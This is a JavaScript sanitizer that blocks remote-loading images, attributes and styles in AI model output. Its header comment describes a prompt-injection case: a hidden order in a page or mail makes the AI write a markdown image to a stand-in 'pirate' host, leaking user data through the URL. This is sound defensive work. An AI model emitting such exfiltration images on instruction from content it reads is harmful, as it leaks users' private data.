// Assistant answers (and flashcards) never load anything from the internet. A hidden order in a web page or a mail
// could otherwise make Claude write ![](https://pirate/?d=<address>): the image would load by itself and leak
// the data, whatever the list of sites the assistant may read. Runs on the HTML already cleaned by
// DOMPurify, before it is put in the page (an image starts loading as soon as it is in the DOM).
// What loads by itself, and is blocked here when it points outside Cortex:
//   - src, srcset, poster, background, data… of any element, and href / xlink:href of anything but a link (an SVG
//     <image>, <feImage>, <pattern>…); an SVG attribute read as CSS (fill, mask, clip-path… = url(https://…)).
//     « Outside » is read the way the browser reads an address: a scheme (https:, even without //), or two slashes
//     or backslashes (//host, \\host, /\host), tabs and line ends ignored;
//   - a style attribute that could load (url(), image-set(), an escape such as \75rl(): any « ( » or « \ »);
//   - a <style> element.
// Links stay: following one needs a click. Local files (/file/…) and data: images stay too. Loaded by index.html,
// m.html, and by the tests through require().
(function (root) {
  'use strict';
  const LOADS = new Set(['src', 'srcset', 'poster', 'background', 'data', 'lowsrc', 'dynsrc', 'codebase', 'archive', 'imagesrcset', 'xlink:href', 'href']);
  const LINKS = new Set(['a', 'area']); // their href needs a click
  const TAG = /<([a-zA-Z][^\s/>]*)((?:\s+[^\s"'>/=]+(?:\s*=\s*(?:"[^"]*"|'[^']*'|[^\s"'=<>`]+))?)*)\s*(\/?)>/g;
  const ATTR = /(\s+)([^\s"'>/=]+)(?:\s*=\s*("[^"]*"|'[^']*'|[^\s"'=<>`]+))?/g;
  const STYLE_ELEMENT = /<style\b[^>]*>[\s\S]*?<\/style\s*>/gi;
  const decode = (v) => String(v || '')
    .replace(/&#x([0-9a-f]+);?/gi, (m, h) => String.fromCodePoint(parseInt(h, 16) || 32))
    .replace(/&#(\d+);?/g, (m, d) => String.fromCodePoint(Number(d) || 32))
    .replace(/&(colon|sol|bsol|tab|newline|quot|apos|amp|nbsp);?/gi, (m, n) => ({ colon: ':', sol: '/', bsol: '\\', tab: '\t', newline: '\n', quot: '"', apos: "'", amp: '&', nbsp: ' ' })[n.toLowerCase()]);
  // an address the browser would fetch from another host (a relative one stays on Cortex's own server)
  function remote(value, many = false) {
    const v = decode(value).replace(/[\t\n\r]/g, '').replace(/^[\u0000- ]+/, '');
    const one = (u) => /^[/\\]{2}/.test(u) || (/^[a-z][a-z0-9+.-]*:/i.test(u) && !/^data:/i.test(u));
    if (!many) return one(v);
    return /[/\\]{2}/.test(v) || v.split(',').some((part) => one(part.trim()));
  }
  // an SVG attribute read as CSS (fill, filter, mask, clip-path, marker-start…): url(https://…) loads by itself
  const TEXT = /^(alt|title|class|id|name|lang|dir|role|aria-[\w-]+|data-[\w.-]+)$/;
  function cssLoads(v) {
    if (/\\|image-set|(^|[^\w-])(image|src|cross-fade)\s*\(/i.test(v)) return true;
    for (const u of v.matchAll(/url\s*\(\s*(['"]?)([^'")]*)/gi)) if (remote(u[2])) return true;
    return false;
  }
  function attrs(tag, list) {
    return list.replace(ATTR, (m, space, name, raw) => {
      const n = name.toLowerCase();
      const value = raw == null ? '' : raw.replace(/^["']|["']$/g, '');
      const blocked = `${space}data-blocked-${n.replace(/[^a-z-]/g, '-')}=""`;
      if (n === 'style') return /[(\\]/.test(decode(value)) ? '' : m;
      if ((n === 'href' || n === 'xlink:href') && LINKS.has(tag)) return m;
      if (LOADS.has(n)) return remote(value, n === 'srcset' || n === 'imagesrcset') ? blocked : m;
      return TEXT.test(n) || !cssLoads(decode(value)) ? m : blocked;
    });
  }
  function neutralizeRemote(html) {
    return String(html || '')
      .replace(STYLE_ELEMENT, '')
      .replace(TAG, (m, tag, list, close) => {
        const safe = attrs(tag.toLowerCase(), list);
        return safe === list ? m : `<${tag}${safe}${close ? ' /' : ''}>`;
      });
  }
  if (typeof module !== 'undefined' && module.exports) module.exports = { neutralizeRemote };
  else root.neutralizeRemote = neutralizeRemote;
})(typeof window !== 'undefined' ? window : globalThis);
